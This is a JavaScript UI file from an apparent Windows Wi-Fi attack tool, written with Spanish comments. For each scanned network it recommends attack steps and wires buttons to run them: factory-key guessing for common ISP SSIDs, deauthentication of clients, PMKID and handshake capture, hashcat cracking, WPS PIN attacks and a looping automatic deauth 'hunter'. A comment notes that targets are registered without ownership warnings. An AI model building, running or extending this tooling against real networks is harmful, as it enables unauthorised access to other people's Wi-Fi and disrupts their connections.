  if (simpleMeta) simpleMeta.textContent = `${bssid} · CH ${ch} · ${sec} · ${sig}`;
  renderHero();
}
window.renderTargetBar = renderTargetBar;

// «✖ Cambiar red» de la barra sticky: quita el objetivo y vuelve al escaneo
// para elegir otra (el flujo natural de selección es scan → clic → Ataque).
// Nota: la antigua tabla de resultados (#attack-results-tbody) se eliminó con
// el panel avanzado; el resultado visible es #flow-result + la consola en vivo.

window.changeTarget = function () {
  window.clearSelection();
  window.showTab('scan');
};

// ── Recomendaciones automáticas según el perfil de la red ──────────────
// Traduce el veredicto del perfilador a pasos CONCRETOS en lenguaje llano,
// con botones que ejecutan la acción (o saltan a la sección que toca).
// Sin nada inventado: si la vía requiere Linux, se dice claramente.
function clearRecommendations() {
  const box = $('target-recs');
  if (box) box.style.display = 'none';
  const list = $('rec-list');
  if (list) list.innerHTML = '';
  renderSectionNA(null); // sin perfil → sin etiquetas «no aplica»
  renderHero();
}
window.clearRecommendations = clearRecommendations;

function recBtn(label, onclick, title) {
  return `<button class="atk-btn" style="padding:3px 11px;font-size:11px;margin:0 4px 2px 0" ` +
    `onclick="${onclick}"${title ? ` title="${esc(title)}"` : ''}>${label}</button>`;
}
const REC_WASH = () => recBtn('&#x1F9FC; Comprobar si tiene WPS', 'recWash()',
  'Detección de WPS (wash en monitor o AIC pasivo); netsh no lo expone. El ataque WPS no tiene ruta nativa en Windows');
const REC_AUTO = () => recBtn('&#x26A1; Ataque completo', 'autoAttack()',
  'Pipeline automático: perfil → modo monitor → captura → convertir → crack → keygen (solo pasos que apliquen).');
const REC_PMKID = () => recBtn('&#x1F4F7; Capturar contrase&ntilde;a', "quickAttack('pmkid')",
  'Captura PMKID 60 s (la evidencia que crackea hashcat).');

function buildRecItems(p) {
  const k = [];
  switch (p.verdict) {
    case 'open':
      k.push('Esta red <b>no está cifrada: no hay contraseña que descifrar</b>. El tráfico se lee tal cual.');
      k.push('Para usarla, conecta el equipo desde el propio Windows (Ajustes de red) — aquí no hace falta crackear nada.');
      break;
    case 'wep':
      k.push('WEP es roto: con suficientes IVs la clave sale en minutos, <b>pero hace falta inyección → solo Linux</b> (local).');

      k.push('En Windows la sección 5 (inyección) está <b>bloqueada por el driver/Npcap (medido: err 31)</b>: no pierdas tiempo ahí.');
      break;
    case 'wpa_legacy':
      k.push('WPA-TKIP: el PMKID no es fiable en la mayoría de APs → hace falta el <b>handshake completo</b>: desconectar clientes y capturar la reconexión.');
      k.push(REC_AUTO() + ' o manual: ' + REC_PMKID() + ' y si sale vacía, &#x1F6AB; Desconectar (barra de arriba).');
      k.push('La desconexión (deauth) <b>requiere inyección → Linux</b>; en Windows solo funciona la captura pasiva.');
      break;
    case 'transition':
      k.push('<b>Primero confirma MFP en Linux</b> (tshark: MFPR=0). Si MFP está activo, el deauth no hará absolutamente nada (netsh no expone MFP: no lo intentes a ciegas).');
      k.push('Si MFP lo permite: deauth + rogue AP solo-WPA2 (sección 7) → handshake clásico → crack.');
      k.push('Alternativa sin deauth: PMKID de la pata WPA2. ' + REC_PMKID());
      k.push(REC_WASH());
      break;
    case 'wpa3_sae':
      k.push('<b>WPA3-SAE puro no se descifra offline</b>: no existe hash que atacar con hashcat. Sé honesto contigo: aquí no hay «crack rápido».');
      k.push('Comprueba si escribe WPS o si hay pata WPA2 oculta: ' + REC_WASH() + ' y la sección 3 (Auditoría WPA3).');
      k.push('Si tiene WPS abierto → PIN WPS (sección 4) es la vía real.');
      k.push('Vías largas: Wacker online (sección 3, lento y ruidoso, solo claves débiles) o portal cautivo (sección 7). Ambas requieren Linux.');
      break;
    case 'enterprise':
      k.push('802.1X (Enterprise) <b>no tiene PSK que crackear</b>: PMKID y handshake no aplican.');
      k.push('Vías reales: validar el certificado del RADIUS o relay EAP (hostapd-mana) — requiere RADIUS propio y Linux.');
      break;
    case 'unknown':
      k.push('netsh no devolvió datos reconocibles para este BSSID. <b>Reescanea</b> y vuelve a seleccionar la red.');
      k.push(recBtn('&#x1F50D; Reescanear ahora', 'recRescan()'));
      break;
    case 'wpa2_psk':
    default:
      k.push('Si tu SSID es de los típicos (Jazztel_, WLAN_, Thomsón/WiFi…), prueba <b>primero las claves de fábrica</b>: segundos, sin antena ni captura. ' +
        recBtn('&#x1F511; Probar claves de fábrica', 'recKeygen()'));
      k.push('Captura la evidencia de la contraseña y, si sale vacía, desconecta clientes para forzar el handshake: ' + REC_AUTO());
      k.push('¿Tiene WPS? netsh no lo ve (lo dice el perfilador): ' + REC_WASH());
      k.push('Con el hash en mano (.22000) ve a la <b>sección 2 (Estrategia de crack)</b>: hashcat corre aquí con tu GPU.');
      k.push('Ojo con el deauth: si el AP tiene MFP activo no desconectará (netsh no expone MFP; confírmalo en Linux antes de insistir).');
      break;
  }
  return k;
}

function renderRecommendations(p) {
  const box = $('target-recs');
  const list = $('rec-list');
  if (!box || !list) return;
  if (!p) { clearRecommendations(); return; }
  const items = buildRecItems(p);
  if (!items.length) { clearRecommendations(); return; }
  list.innerHTML = items.map(it => `<li style="margin-bottom:5px">${it}</li>`).join('');
  box.style.display = 'block';
}
window.renderRecommendations = renderRecommendations;

// Acciones de los botones de recomendaciones (definidas aquí para que ningún
// onclick inline quede huérfano). Abren antes la sección que toca: si está
// plegada, el scrollIntoView no la mostraría.
window.recKeygen = function () {
  window.useTargetForKeygen();
  const r = window.keygenRun();
  jumpSection('sec-access');
  setTimeout(() => $('keygen-out')?.scrollIntoView({ behavior: 'smooth', block: 'center' }), 400);
  return r;
};
window.recWash = function () {
  log('[wps] detección (wash/AIC pasivo); el ataque WPS nativo (AIC) se lanza desde Atacar en Auto o desde el panel WPS.', 'info');
  return window.doCmd('wps_scan', window.doWpsScanAny);
};
// 2026-12-03: arranque automático + reintentos. El usuario NO debe pulsar
// «Escanear»: se escanea solo al abrir y se reintenta con backoff; si sigue a
// 0 redes se reintenta en background (sin bloquear) en vez de esperar un clic.
window._autoScanRunning = false;
window.autoScanOnStartup = async function () {
  if (window._autoScanRunning) return;
  if (window.attackIsBusy && window.attackIsBusy()) return;
  window._autoScanRunning = true;
  try {
    const MAX = 3;
    for (let attempt = 1; attempt <= MAX; attempt++) {
      log('Auto-scan al arrancar: intento ' + attempt + '/' + MAX + ' (no hace falta pulsar «Escanear»)…', 'info');
      try { await window.doScan({ auto: true }); } catch (e) { console.error('Auto-scan intento ' + attempt + ' falló:', e); }
      if ((lastNets || []).length) return true;
      if (attempt < MAX) await new Promise(r => setTimeout(r, 2000 + attempt * 1500));
    }
    log('Auto-scan: 0 redes tras ' + MAX + ' intentos. No te pido clic; reintento en 30 s. ' +
        'Si tu adaptador está en WinUSB/monitor o es AIC8800D80, usa la vía AIC/USB crudo.', 'warn');
    if (window._autoScanRetry) clearTimeout(window._autoScanRetry);
    window._autoScanRetry = setTimeout(() => { if (!(window.attackIsBusy && window.attackIsBusy())) window.autoScanOnStartup(); }, 30000);
    return false;
  } finally { window._autoScanRunning = false; }
};

window.recRescan = function () {
  window.showTab('scan');
  return window.doScan();
};

// ── Chips de salto + acordeón de secciones (2-8 plegables) ─────────────
// La sección 1 (Flujo principal) es un div siempre visible; las demás son
// <details> con acordeón: al abrir una se cierran las demás.
window.jumpSection = function (id) {
  const el = document.getElementById(id);
  if (!el) return;
  if (el.tagName === 'DETAILS') el.open = true;
  el.scrollIntoView({ behavior: 'smooth', block: 'start' });
};

document.querySelectorAll('details.atk-section').forEach(d => {
  d.addEventListener('toggle', () => {
    if (!d.open) return;
    document.querySelectorAll('details.atk-section').forEach(o => {
      if (o !== d) o.open = false;
    });
  });
});

// Etiqueta «no aplica a esta red» en los chips, según el veredicto del
// perfilador. SOLO informativa: nada se bloquea (regla de gating del proyecto).
const SECTION_NA = {
  open:       ['sec-crack', 'sec-wpa3', 'sec-inject'], // sin cifrado: nada que crackear ni deauth
  enterprise: ['sec-crack', 'sec-wpa3', 'sec-inject'], // sin PSK: crack/deauth no aplican
  wep:        ['sec-wpa3'],
  wpa_legacy: ['sec-wpa3'],
  wpa2_psk:   ['sec-wpa3'],
  transition: [],
  wpa3_sae:   [],
  unknown:    [],
};
function renderSectionNA(p) {
  const na = (p && SECTION_NA[p.verdict]) || [];
  ['sec-crack', 'sec-wpa3', 'sec-inject'].forEach(id => {
    const tag = $('na-' + id);
    if (tag) tag.classList.toggle('on', na.includes(id));
  });
}
window.renderSectionNA = renderSectionNA;

// ── Héroe "Para esta red": flujo único visual por veredicto ────────────
// Sin jerga técnica: la red elegida manda. Los botones llaman SOLO a flujos
function flowResult(msg) {
  const el = $('flow-result');
  if (!el) return;
  if (!msg) { el.style.display = 'none'; el.textContent = ''; return; }
  el.textContent = msg;
  el.style.display = 'block';
}
window.flowResult = flowResult;

function heroBtn(label, onclick, cls, title) {
  return `<button class="atk-btn ${cls || ''}" onclick="${onclick}"` +
    (title ? ` title="${title}"` : '') + `>${label}</button>`;
}

function renderHero() {
  const title = $('hero-title'), desc = $('hero-desc'), btns = $('hero-btns');
  if (!title || !desc || !btns) return;
  const bssid = valOrEmpty($('attack-bssid')?.value);
  const n = (typeof lastNets !== 'undefined' ? lastNets : []).find(
    x => bssid && (x.bssid || '').toUpperCase() === bssid.toUpperCase());
  const p = (window._profile &&
    (window._profile.bssid || '').toUpperCase() === (bssid || '').toUpperCase())
    ? window._profile : null;
  // Luces 1-2-3: objetivo · antena · perfil
  const lt = $('hero-l-target'), la = $('hero-l-ant'), lp = $('hero-l-prof');
  if (lt) {
    lt.textContent = bssid
      ? `1 · Objetivo: ${(n?.ssid || p?.ssid || 'red')} · ${bssid}${(n?.channel ?? p?.channel) ? ' · CH ' + (n?.channel ?? p?.channel) : ''}`
      : '1 · Objetivo: — elige una red';
    lt.className = 'hero-light' + (bssid ? ' ok' : '');
  }
  const antOk = window._usbAlive === true;
  if (la) {
    la.textContent = antOk ? '2 · Antena: lista' : '2 · Antena: sin verificar';
    la.className = 'hero-light' + (antOk ? ' ok' : ' warn');
  }
  if (lp) {
    lp.textContent = p ? `3 · Perfil: ${p.title}` : '3 · Perfil: —';
    lp.className = 'hero-light' + (p ? ' ok' : '');
  }
  if (!bssid) {
    title.innerHTML = '&#x1F3AF; Para esta red';
    desc.textContent = 'Elige una red del escaneo y aquí verás el camino recomendado para ella, paso a paso.';
    btns.innerHTML =
      heroBtn('&#x1F50D; Escanear redes', "showTab('scan')", 'atk-btn--green') +
      heroBtn('&#x1F50D; Verificar antena', 'usbRawStatus()', '');
    return;
  }
  const v = p?.verdict || 'unknown';
  const ssid = n?.ssid || p?.ssid || 'esta red';
  const B = [];
  const handshakeBtn = heroBtn('&#x1F3AF; Capturar handshake', 'usbRawHandshake()',
    'atk-btn--green', 'Deauth + captura con la misma antena y conversión a .22000');
  const crackBtn = heroBtn('&#x1F512; Crackear', "doCmd('pmkid_crack', crackPmkid)",
    'atk-btn--red', 'hashcat contra el .22000 capturado');
  const washBtn = heroBtn('&#x1F9FC; Comprobar WPS', 'recWash()',
    'atk-btn--blue', 'Detección wash/AIC pasiva. El ataque WPS no tiene ruta nativa en Windows');
  const verifyBtn = antOk ? '' :
    heroBtn('&#x1F50D; Verificar antena', 'usbRawStatus()', '');
  switch (v) {
    case 'open':
      title.innerHTML = '&#x1F310; Red abierta — sin contraseña';
      desc.textContent = `${ssid}: no hay nada que descifrar. Conéctate desde Windows; solo audita tu propia red.`;
      btns.innerHTML = heroBtn('&#x1F517; Conectar', 'wifiConnect()', 'atk-btn--green') + verifyBtn;
      break;
    case 'wep':
      title.innerHTML = '&#x1F511; WEP — solo Linux (inyección)';
      desc.textContent = `${ssid}: WEP se rompe con inyección y este equipo solo la hace en Linux. Genera el kit y sigue en WSL2.`;
      btns.innerHTML = washBtn + verifyBtn;
      break;
    case 'wpa_legacy':
      title.innerHTML = '&#x1F511; WPA clásico — handshake completo';
      desc.textContent = `${ssid}: el PMKID no es fiable aquí; hay que forzar la reconexión y capturar el handshake.`;
      btns.innerHTML = handshakeBtn + crackBtn + verifyBtn;
      break;
    case 'transition':
      title.innerHTML = '&#x21C4; Transición WPA2+WPA3 — confirma MFP';
      desc.textContent = `${ssid}: antes de atacar confirma MFP en Linux. Si lo permite: handshake clásico; si no: PMKID de la pata WPA2.`;
      btns.innerHTML = handshakeBtn + washBtn + verifyBtn;
      break;
    case 'wpa3_sae':
      title.innerHTML = '&#x1F409; WPA3 puro — sin crack offline';
      desc.textContent = `${ssid}: SAE no deja hash. Comprueba WPS: si está abierto, el PIN es la vía real.`;
      btns.innerHTML = washBtn + heroBtn('&#x1F409; Auditar WPA3', 'wpa3Audit()', 'atk-btn--orange') + verifyBtn;
      break;
    case 'enterprise':
      title.innerHTML = '&#x1F3E2; Enterprise — sin PSK';
      desc.textContent = `${ssid}: 802.1X no tiene contraseña compartida que crackear. Requiere RADIUS en Linux.`;
      btns.innerHTML = verifyBtn;
      break;
    case 'wpa2_psk':
    default:
      title.innerHTML = `&#x1F3AF; ${esc(ssid)} — camino recomendado`;
      desc.textContent = '1º prueba claves de fábrica (segundos), 2º captura el handshake, 3º crackéalo. ¿WPS? compruébalo en paralelo.';
      btns.innerHTML =
        heroBtn('&#x1F511; Probar claves de fábrica', 'recKeygen()', 'atk-btn--blue') +
        handshakeBtn + crackBtn + washBtn + verifyBtn;
      break;
  }
  if (v === 'unknown') {
    desc.textContent = 'Reescanea y vuelve a elegir la red para perfilarla.';
    btns.innerHTML = heroBtn('&#x1F50D; Reescanear', 'recRescan()', 'atk-btn--green') + verifyBtn;
  }
}
window.renderHero = renderHero;

// ── Tabs ─────────────────────────────────────────────────────────────────
// Delegación en el sidebar: un único listener para todos los nav-btn, a prueba
// de escapes de Vite en `onclick` inline y de que un botón pierda su atributo.
// showTab es idempotente, así que el onclick inline de respaldo no molesta.
document.querySelector('.sidebar')?.addEventListener('click', (ev) => {
  const btn = ev.target instanceof Element ? ev.target.closest('.nav-btn') : null;
  if (!btn || !btn.id) return;
  try { window.showTab(btn.id.replace(/^nav-/, '')); }
  catch (e) { console.error('tab click:', e); }
});

window.showTab = function (id) {
  // Fusión Ataque+Consola: el tab Consola redirige a Atacar (el verbose vive
  // allí). Se conserva el id por compatibilidad con llamadas antiguas.
  if (id === 'console') id = 'attack';
  try {
    const tab = $(`tab-${id}`);
    const nav = $(`nav-${id}`);
    if (!tab || !nav) { log(`showTab: pestaña desconocida '${id}'`, 'error'); return; }
    if (activeTab === id && tab.classList.contains('active')) return; // ya estamos aquí
    document.querySelectorAll('.tab.active').forEach(t => t.classList.remove('active'));
    document.querySelectorAll('.nav-btn.active').forEach(b => b.classList.remove('active'));
    tab.classList.add('active');
    nav.classList.add('active');
    activeTab = id;
    // Un único refresco por cambio de tab (no por evento de ataque):
    //  · Atacar → redibuja historial + vuelca la salida viva acumulada.
    //  · Escanear → refresca la salida rápida y su scroll.
    if (id === 'attack') {
      _renderConsoleTail();
      _flushLive();
      // Héroe "Para esta red": repinta el camino recomendado al entrar.
      renderHero();
      // Veredicto de hardware informativo (sin gating: nada se bloquea).
      if (window.applyHardwareGates) window.applyHardwareGates();
    } else if (id === 'scan') {
      const mini = $('mini-cv');
      if (mini) { mini.textContent = logLines.slice(-3).join('\n'); queueScroll(mini); }
      // FAIL-SAFE del lock: si un ataque murió sin emitir attack-completed
      // (crash del proceso, kill externo…), el lock quedaría puesto para siempre
      // y el Escanear deshabilitado. Al volver al tab Escanear, si el backend no
      // tiene procesos vivos, libera el lock automáticamente.
      if (attackIsBusy()) {
        window.__invoke('list_attack_processes').then(r => {
          const out = (r?.output || '') + ' ' + (r?.stderr || '');
          let vivos;
        try { const j = JSON.parse(out.trim()); const arr = Array.isArray(j) ? j : (j.processes || j.attacks || j.running || null); vivos = Array.isArray(arr) ? arr.length > 0 : (typeof j.count === 'number' ? j.count > 0 : null); } catch (e) { vivos = null; }
        if (vivos === null) vivos = /PID|\d{3,}/.test(out) && !/no hay|none|0 procesos|no running/i.test(out);
          if (!vivos && !window._autoStop) {
            log('Lock de ataque liberado automáticamente (no quedan procesos vivos).', 'info');
            setAttackRunning(false);
            currentAttackId = null;
          }
        }).catch(() => {});
      }
    }
    try { if (tab) tab.scrollIntoView({ behavior: 'smooth', block: 'start' }); } catch (e) {}
    _flushLog();
  } catch (e) {
    log(`showTab error: ${e}`, 'error');
  }
};

// ── Render rows ───────────────────────────────────────────────────────────
function sigChars(sig) {
  const c = Math.max(0, Math.min(100, sig));
  return c >= 75 ? '▂▄▆█'
       : c >= 50 ? '▂▄▆'
       : c >= 25 ? '▂▄'
       : '▁';
}

function sigColor(sig) {
  const c = Math.max(0, Math.min(100, sig));
  return `hsl(140, 70%, ${18 + c * 0.37}%)`;
}

function secColor(sec) {
  if (!sec || /abierta|open/i.test(sec)) return 'var(--gray)';
  return 'var(--accent)';
}

function rowsHtml(nets) {
  if (!nets.length) {
    return `
      <tr class="empty-row">
        <td colspan="8">
          <div class="empty-state">
            <span class="ei">&#128247;</span>
            <p>No se encontraron redes en este escaneo.</p>
          </div>
        </td>
      </tr>`;
  }

  // 1.0.117: gemelas de doble banda = mismo SSID, BSSID distinta (no son
  // duplicados: son radios distintas del mismo router). La 2ª+ aparición
  // se etiqueta «↳ banda» y se atenúa para que no parezcan copias.
  const seenSsid = new Set();
  return nets.map((n, i) => {
    const ssidKey = String(n.ssid || '').trim();
    const taggable = !!ssidKey && ssidKey !== 'Red oculta';
    const isTwin = taggable && seenSsid.has(ssidKey);
    if (taggable) seenSsid.add(ssidKey);
    const band = !n.channel ? '' : (n.channel <= 14 ? '2.4 GHz' : '5 GHz');
    const twinTag = isTwin ? ` <span style="color:var(--muted);font-size:.85em">↳ ${band}</span>` : '';
    return `
    <tr style="cursor:pointer;${isTwin ? 'opacity:.72' : ''}"
        data-bssid="${esc(n.bssid || '')}"
        data-ssid="${esc(n.ssid)}"
        data-signal="${n.signal ?? 0}"
        data-channel="${n.channel ?? 0}"
        data-security="${esc(n.security || 'Abierta')}"
        data-index="${i}">
      <td class="td-bar" style="color:${sigColor(n.signal)}">${sigChars(n.signal)}</td>
      <td class="td-ssid" title="${esc(n.ssid)}">${esc(n.ssid)}${twinTag}</td>
      <td class="td-num" style="color:${sigColor(n.signal)};text-align:right">${n.signal}%</td>
      <td class="td-num" style="color:var(--muted);text-align:right">${n.channel ?? '–'}</td>
      ${clientCountCell(n.bssid)}
      ${wpsCell(n.bssid)}
      <td><span class="sec-badge"
               style="background:${secColor(n.security)}22;color:${secColor(n.security)};
                      border:1px solid ${secColor(n.security)}55;padding:3px 10px;
                      border-radius:99px;font-size:11px;font-weight:600">
              ${esc(n.security || 'Abierta')}
            </span></td>
      <td class="td-bssid">${esc(n.bssid || '—')}</td>
    </tr>
    ${clientDetailRow(n.bssid)}
  `;
  }).join('');
}

// D-19/WPS: columna WPS de la tabla principal. `–` = no medido; NO equivale a
// no WPS. Sólo datos reales de `wash_scan` (`WashEntry`) o campos WPS que traiga
// el scan. No se infiere WPS desde WPA2/WPA3. Se conserva por BSSID canónico.
window._wpsInfo = window._wpsInfo || Object.create(null);

// E0-35/E0-36: celda «Clientes» de la tabla. Sin medición = «–» (nunca un 0
// falso), con el motivo real en el tooltip si el backend lo conoce.
function clientCountCell(bssid) {
  const key = String(bssid || '').toUpperCase();
  const cc = key ? (window._clientCounts || {})[key] : null;
  if (!cc) {
    const why = key ? (window._clientSkips || {})[key] : '';
    const tip = why ? `No medido: ${why}` : 'Sin medir en la última captura pasiva';
    return `<td class="td-num" style="text-align:right;color:var(--muted)" title="${escAttr(tip)}">–</td>`;
  }
  const list = cc.clients || [];
  const n = list.length;
  const noun = n === 1 ? 'cliente' : 'clientes';
  const tip = `${n} cliente(s) vistos en ${cc.seconds || '?'} s de captura pasiva (cota inferior). `
    + (n ? 'Clic para ver las MAC.' : 'Puede haber clientes dormidos o en otra banda.');
  return `<td class="td-num td-clients" style="text-align:right;color:${n ? 'var(--text)' : 'var(--muted)'}">`
    + `<span class="client-count" data-bssid="${esc(key)}" title="${escAttr(tip)}" `
    + `style="cursor:pointer;text-decoration:underline dotted">&#128101; ${n} ${noun}</span></td>`;
}

// Detalle expandido de clientes de una red. Se inserta como fila bajo la red
// (no popup) para que las MACs queden agrupadas por BSSID y visibles sin salir
// de la tabla. La fila empieza plegada; la abre el clic en «Clientes».
function clientDetailRow(bssid) {
  const key = String(bssid || '').toUpperCase();
  const cc = key ? (window._clientCounts || {})[key] : null;
  const why = key ? (window._clientSkips || {})[key] : '';
  const base = 'background:var(--surface2);border-top:1px solid var(--border);'
    + 'font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:11.5px;'
    + 'line-height:1.65;padding:7px 10px;color:var(--text)';
  if (!cc) {
    return `<tr class="client-detail-row" data-detail-for="${esc(key)}" style="display:none">`
      + `<td colspan="8" style="${base}"><strong>${esc(key)}</strong>: sin medición`
      + (why ? ` — ${esc(why)}` : '')
      + '. Usa «Contar clientes».</td></tr>';
  }
  const list = (cc.clients || []).map(esc).join('<br>');
  const n = (cc.clients || []).length;
  const route = cc.route ? ` · ruta ${esc(cc.route)}` : '';
  return `<tr class="client-detail-row" data-detail-for="${esc(key)}" style="display:none">`
    + `<td colspan="8" style="${base}"><strong>${esc(key)}</strong> · <strong>${n}</strong> cliente(s)`
    + ` · ventana ${esc(cc.seconds || '?')} s${route}<br>`
    + (list || '<span style="color:var(--muted)">Sin MACs</span>')
    + `<div style="color:var(--muted);margin-top:3px">Cota inferior: solo STAs que transmitieron. `
    + `Un cliente dormido o en otra banda puede no aparecer.</div></td></tr>`;
}

// Celda «WPS» de la tabla principal (detección pasiva, cont. 111): solo dato
// real de la última captura pasiva (`_wpsInfo`: IE WPS parseado o AP visto sin
// IE). «–» = no medido (nunca «sin WPS» inventado). El ataque WPS nativo
// (E0-46, enrollee AIC por USB crudo) se lanza desde Atacar en modo Auto solo
// si la red tiene WPS activo y métodos usables, o manualmente desde su panel.
function wpsCell(bssid) {
  const key = String(bssid || '').toUpperCase();
  const info = key ? (window._wpsInfo || {})[key] : null;
  if (!info) {
    return `<td class="td-num td-wps" style="text-align:right;color:var(--muted)" title="WPS sin medir en la última captura pasiva">–</td>`;
  }
  if (info.wps_known) {
    const d = wpsDetail(info);
    const ver = info.wps_version ? 'WPS ' + info.wps_version : 'WPS';
    const estado = info.wps_locked
      ? '<b style="color:var(--red)">● LOCKED</b>'
      : '<span style="color:var(--green)">● abierta</span>';
    const when = info.measuredAt ? ' · medido ' + new Date(info.measuredAt).toLocaleTimeString() : '';
    const tip = escAttr(d.tip + when);
    return `<td class="td-wps" style="text-align:right" title="${tip}">${esc(ver)} ${estado}</td>`;
  }
  if (info.wps_seen) {
    const when = info.measuredAt ? ' · medido ' + new Date(info.measuredAt).toLocaleTimeString() : '';
    return `<td class="td-wps" style="text-align:right;color:var(--muted)" title="AP visto en la captura pasiva sin IE WPS (medido)${escAttr(when)}">○ sin WPS</td>`;
  }
  return `<td class="td-num td-wps" style="text-align:right;color:var(--muted)" title="WPS sin medir en la última captura pasiva">–</td>`;
}

// Detalle (MACs) de una red medida. Se muestra en #clients-detail sin sacar al
// usuario de la pestaña Escanear.
window.showClientsDetail = function (bssid) {
  const box = $('clients-detail');
  if (!box) return;
  const key = String(bssid || '').toUpperCase();
  const cc = (window._clientCounts || {})[key];
  if (!cc) {
    const why = (window._clientSkips || {})[key];
    box.innerHTML = `<strong>${esc(key)}</strong>: sin medición`
      + (why ? ` — ${esc(why)}` : '') + '. Usa «Contar clientes».';
    box.style.display = 'block';
    return;
  }
  const n = (cc.clients || []).length;
  const list = (cc.clients || []).map(esc).join('<br>');
  const route = cc.route ? ` · ruta ${esc(cc.route)}` : '';
  box.innerHTML = `<strong>${esc(key)}</strong> · <strong>${n}</strong> cliente(s) vistos`
    + ` · ventana ${esc(cc.seconds)} s/canal${route} (cota inferior: solo STAs que transmitieron).`
    + (n ? `<div style="margin-top:5px">${list}</div>` : '')
    + `<div style="margin-top:5px;color:var(--muted)">Un cliente dormido o en otra banda puede no aparecer; 0 no significa «sin clientes» absoluto.</div>`;
  box.style.display = 'block';
};

// ── Cazador automático de handshake ──────────────────────────────────────────
// D-19: NO arranca solo al seleccionar objetivo. Pulsar Atacar; el objetivo se
// registra (sin avisos de propiedad) y `maybeStartAutoHunt` lo relanza tras ataque.
// caza en bucle con deauth+watch y para con EAPOL o con «Detener».
const HUNTER_KEY = 'uifipill_hunter_target';
window._hunterActive = false;
window._hunterRunning = false;
window._hunterTimer = null;
window._hunterResumeTimer = null; // F3 cont.88: reanudación pendiente cancelable
window._hunterResumeGen = 0;      // F3 cont.88: invalida reanudaciones antiguas
window._hunterCycle = 0;
window._hunterTarget = null;
// Token de generación: invalida ciclos en vuelo cuando cambia el objetivo o se
// detiene/pausa. Sin esto, un ciclo a mitad de un await podía seguir y
// transmitir deauth al BSSID ANTERIOR tras seleccionar otra red.
window._hunterGen = 0;
window._hunterMissCycles = 0;

// ── Roles de radio medidos (fix 2026-11-30) ────────────────────────────────
// RT3070 (TX raw) y RT73 (monitor/captura Npcap) son DOS chips distintos.
// Mientras el RT3070 está en WinUSB NO aparece en netsh/detect_adapters; si
// aparece, está en netr28ux y NO puede transmitir por USB crudo. Regla medida:
// el monitor/captura va SIEMPRE a la radio libre (RT73), nunca al chip de TX;
// si se usara el mismo chip, al rebindearlo a WinUSB se perdería la captura.
window.uifipillPickRoles = function (adapters) {
  const list = (adapters || []).filter(a => a && a.guid);
  const txt = a => String(
    ((a && a.chipset) || '') + ' ' +
    ((a && a.name) || '') + ' ' +
    ((a && a.chipset_key) || '')
  ).toLowerCase();
  const is3070 = a => /rt3070|rt2870|802\.11n usb wireless|148f:3070|148f:5370/.test(txt(a));
  const is73 = a => /rt73|148f:2573/.test(txt(a));
  const monitor = list.find(a => a.monitor_capable && is73(a))
    || list.find(a => a.monitor_capable && !is3070(a))
    || list.find(a => a.monitor_capable)
    || null;
  // `any` = primer adaptador WiFi (puede estar en managed y servir para
  // captura EAPOL, pero NO se usa como monitor). Antes `monitor` caía a
  // list[0]: con solo un AIC8800 (monitor_capable=false) el cazador
  // arrancaba contra una radio que no entrega RX en monitor y reintentaba
  // cada 15 s sin diagnóstico.
  const any = list[0] || null;
  // Presente en netsh = sigue en netr28ux (aún no preparado para TX WinUSB).
  const txManaged = list.find(a => is3070(a)) || null;
  const dual = !!(monitor && txManaged && monitor.guid !== txManaged.guid);
  const monitorReason = monitor ? '' : (any
    ? 'ningún adaptador anuncia modo monitor Npcap (' + (any.chipset || any.name || any.guid) + ')'
    : 'sin adaptadores WiFi');
  return { monitor, txManaged, dual, any, monitorReason };
};

// AIC8800D80 (HOCO HI34): monitor Npcap = 0 tramas (medido 2026-11-27); su vía
// real es WinUSB (aic_deauth / aic_handshake). Fuente única del detector.
window.uifipillIsAic = function (a) {
  if (!a) return false;
  return /aic8800|a69c:8d83/i.test(String(
    ((a.chipset) || '') + ' ' + ((a.name) || '') + ' ' + ((a.chipset_key) || '')));
};

// Canal 802.11 → MHz (para el panel AIC, que trabaja con frecuencia).
window.channelToFreqMhz = function (channel) {
  const ch = parseInt(channel, 10);
  if (!(ch >= 1)) return null;
  if (ch === 14) return 2484;
  if (ch <= 13) return 2407 + ch * 5;
  if (ch >= 32 && ch <= 177) return 5000 + ch * 5;
  return null;
};

// Banda de un canal 802.11: '2.4 GHz' | '5 GHz' ('' si se desconoce).
window.bandOfChannel = function (channel) {
  const f = window.channelToFreqMhz(channel);
  if (!f) return '';
  return f >= 4900 ? '5 GHz' : '2.4 GHz';
};

// Normaliza el resultado de verify_channel_rf. El backend devuelve un objeto
// {success,message,packets,beacons,dominant,target_hits,rx_alive}; el fallback
// por regex mantiene compatibilidad con el string antiguo.
window.channelVerify = function (v) {
  if (v && typeof v === 'object') return v;
  const s = String(v == null ? '' : v);
  const m = s.match(/canal dominante:\s*(\d+)\s*\((\d+) beacons,\s*(\d+) total\)/);
  const t = s.match(/beacons objetivo:\s*(\S+)/);
  const pk = s.match(/tramas:\s*(\d+)/);
  const beacons = m ? (parseInt(m[3], 10) || 0) : 0;
  return {
    success: !/^(Error|captura fallo|leer pcap|pcap|magic)/i.test(s),
    message: s,
    packets: pk ? (parseInt(pk[1], 10) || 0) : 0,
    beacons,
    dominant: m ? (parseInt(m[1], 10) || 0) : 0,
    target_hits: t && t[1] !== 'n/d' ? (parseInt(t[1], 10) || 0) : 0,
    rx_alive: pk ? (parseInt(pk[1], 10) || 0) > 0 : beacons > 0,
  };
};

// Vía medida con AIC8800D80 sola (2026-12-03): deauth + captura EAPOL +
// `.22000` + hashcat en UN paso por WinUSB (UAC). Fuente única para el panel
// AIC, el cazador, el Modo IA y el auto-ataque: nadie duplica la conversión
// canal→MHz ni la llamada. Éxito = `.cracked` real (backend), nunca simulado.
window.runAicHandshake = async function (opts) {
  const o = opts || {};
  const bssid = String(o.bssid || '').trim().toLowerCase();
  const ssid = String(o.ssid || '').trim();
  const ch = parseInt(o.channel, 10) || 0;
  const freq = parseInt(o.freq, 10) || window.channelToFreqMhz(ch);
  const client = String(o.client || '').trim().toLowerCase();
  const macRe = /^[0-9a-f]{2}(:[0-9a-f]{2}){5}$/;
  const fail = (m) => ({ success: false, message: m, pcap: '', hash22000: '', cracked: '', output: '', crack_delegated: false, hash_count: 0 });
  if (!macRe.test(bssid)) return fail('BSSID inválido para AIC handshake');
  if (!ssid) return fail('SSID obligatorio para el .22000 de AIC (red oculta: escríbelo)');
  if (!freq) return fail('canal/frecuencia desconocidos: selecciona la red en Escanear');
  if (client && !macRe.test(client)) return fail('cliente MAC inválido (vacío = autodescubre)');
  if (!(await window.ensureAttackTargetAuthorized({
    bssid, ssid, channel: ch, freq, source: 'runAicHandshake',
  }))) return fail('Ataque bloqueado: objetivo sin BSSID válido');
